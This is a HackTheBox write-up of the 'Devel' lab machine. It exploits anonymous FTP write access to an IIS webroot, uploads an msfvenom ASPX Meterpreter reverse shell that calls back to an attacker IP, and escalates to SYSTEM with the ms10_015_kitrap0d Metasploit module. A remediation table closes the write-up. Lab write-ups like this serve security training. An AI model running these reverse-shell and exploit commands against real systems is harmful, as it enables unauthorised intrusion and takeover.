# Devel — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.148.118 | **Attacker IP:** 10.10.15.130

## Machine info

![Devel machine card](images/01-machine-card.png)

## Summary

**Devel** is a HackTheBox machine built around an anonymous FTP service that shares the same root directory as the IIS web server, allowing an unauthenticated upload to be served and executed directly over HTTP, followed by a kernel-level local exploit for full system compromise.

**Attack chain:** Anonymous FTP Access → ASPX Upload → Meterpreter Session → ms10_015_kitrap0d Privilege Escalation → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.148.118

PORT   STATE SERVICE VERSION
21/tcp open  ftp     Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 03-18-17  01:06AM       <DIR>          aspnet_client
| 03-17-17  04:37PM                  689 iisstart.htm
|_03-17-17  04:37PM               184946 welcome.png
| ftp-syst: 
|_  SYST: Windows_NT
80/tcp open  http    Microsoft IIS httpd 7.5
|_http-server-header: Microsoft-IIS/7.5
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: IIS7
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The open ports identified the target as a Windows host running IIS 7.5, with the FTP service already exposing anonymous access and a file listing consistent with the web server's own content.

## 2. Anonymous FTP Access to the IIS Webroot

The FTP service accepted anonymous logins, so an interactive session was opened to browse the share.

```
ftp 10.129.148.118

Connected to 10.129.148.118.
220 Microsoft FTP Service
Name (10.129.148.118:kaskamilla): Anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password: 
230 User logged in.
Remote system type is Windows_NT.
```

```
ftp> ls

229 Entering Extended Passive Mode (|||49159|)
150 Opening ASCII mode data connection.
03-18-17  01:06AM       <DIR>          aspnet_client
03-17-17  04:37PM                  689 iisstart.htm
03-17-17  04:37PM               184946 welcome.png
226 Transfer complete.
```

The listing already matched the files served by IIS on port 80, `iisstart.htm` and `welcome.png`, indicating the FTP root and the web server's document root were the same directory. Both files were downloaded locally, and the source of `iisstart.htm` showed it simply renders `welcome.png` as the page's artwork:

```
<a href="http://go.microsoft.com/fwlink/?linkid=66138&amp;clcid=0x409"><img src="welcome.png" alt="IIS7" width="571" height="411" /></a>
```

`welcome.png` itself is the default IIS7 artwork served by the site:

![Default IIS7 artwork (welcome.png) served from the shared FTP/web root](images/02-iis-webroot.png)

The `aspnet_client/system_web/2_0_50727/` directory was also browsed but contained no files, a dead end.

## 3. Remote Code Execution via Malicious ASPX Upload

Since FTP write access reached the live webroot, an ASPX reverse shell payload was generated:

```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.15.130 LPORT=4444 -f aspx -o virus.aspx

Payload size: 355 bytes
Final size of aspx file: 2878 bytes
Saved as: virus.aspx
```

The payload was then uploaded over the same anonymous FTP session:

```
put virus.aspx

local: virus.aspx remote: virus.aspx
229 Entering Extended Passive Mode (|||49167|)
150 Opening ASCII mode data connection.
226 Transfer complete.
2918 bytes sent in 00:00 (36.83 KiB/s)
```

A Metasploit handler was configured to catch the callback:

```
use multi/handler
set lhost 10.10.15.130
set lport 4444
set payload windows/meterpreter/reverse_tcp
```

The payload was then triggered simply by requesting it over HTTP, since the FTP root doubled as the IIS document root:

```
curl http://10.129.148.118/virus.aspx
```

![Meterpreter session opened via the ASPX webshell](images/03-meterpreter-session.png)

## 4. Privilege Escalation via ms10_015_kitrap0d

With an initial foothold as the IIS application pool identity, `post/multi/recon/local_exploit_suggester` was run against the session to identify local privilege escalation paths:

```
use local_exploit_suggester
set session 1
exploit
```

```
[*] 10.129.148.118 - Collecting local exploits for x86/windows...
[*] 10.129.148.118 - 268 exploit checks are being tried...
[+] 10.129.148.118 - exploit/windows/local/bypassuac_comhijack: The target appears to be vulnerable. Windows 7 appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/bypassuac_eventvwr: The target appears to be vulnerable. Version Windows 7 appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/cve_2020_0787_bits_arbitrary_file_move: The service is running, but could not be validated. Vulnerable Windows 7/Windows Server 2008 R2 build detected!
[+] 10.129.148.118 - exploit/windows/local/ms10_015_kitrap0d: The service is running, but could not be validated. Version Windows 7 detected but not confirmed vulnerable
[+] 10.129.148.118 - exploit/windows/local/ms10_092_schelevator: The service is running, but could not be validated. Target OS Windows 7 (6.1 Build 7600). matches a vulnerable version
[+] 10.129.148.118 - exploit/windows/local/ms13_053_schlamperei: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/ms13_081_track_popup_menu: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/ms14_058_track_popup_menu: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/ms15_004_tswbproxy: The service is running, but could not be validated. Version Windows 7 detected but not confirmed vulnerable
[+] 10.129.148.118 - exploit/windows/local/ms15_051_client_copy_image: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/ms16_016_webdav: The service is running, but could not be validated. 32-bit target detected
[+] 10.129.148.118 - exploit/windows/local/ms16_032_secondary_logon_handle_privesc: The service is running, but could not be validated. Windows session with multiple CPU cores detected
[+] 10.129.148.118 - exploit/windows/local/ms16_075_reflection: The target appears to be vulnerable. Target appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/ms16_075_reflection_juicy: The target appears to be vulnerable. Version Windows 7 appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/ntusermndragover: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.148.118 - exploit/windows/local/ppr_flatten_rec: The target appears to be vulnerable. Revision 16385 appears vulnerable
[+] 10.129.148.118 - exploit/windows/persistence/bits: The target is vulnerable. Likely exploitable
```

`ms10_015_kitrap0d` was selected and configured against the existing session:

```
use exploit/windows/local/ms10_015_kitrap0d
set session 1
set lhost 10.10.15.130
set lport 5555
```

![SYSTEM-level Meterpreter session via ms10_015_kitrap0d](images/04-kitrap0d-privesc.png)

SYSTEM privileges were then confirmed and a native shell obtained:

```
getuid

Server username: NT AUTHORITY\SYSTEM
```

```
meterpreter > shell

Process 3072 created.
Channel 1 created.
Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.
```

Both target files were present directly on the desktops of `babis` and `Administrator`.

![User target file](images/05-user-flag.png)

![Root target file](images/06-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| Anonymous FTP access shared the same document root as the IIS web server, allowing unauthenticated upload and execution of an ASPX webshell | Disable anonymous FTP access and keep the FTP root isolated from the web server's document root |
| Unpatched Windows 7 kernel vulnerable to `ms10_015_kitrap0d`, letting any local user escalate to `NT AUTHORITY\SYSTEM` | Apply the MS10-015 security update and keep the OS on a current patch level |
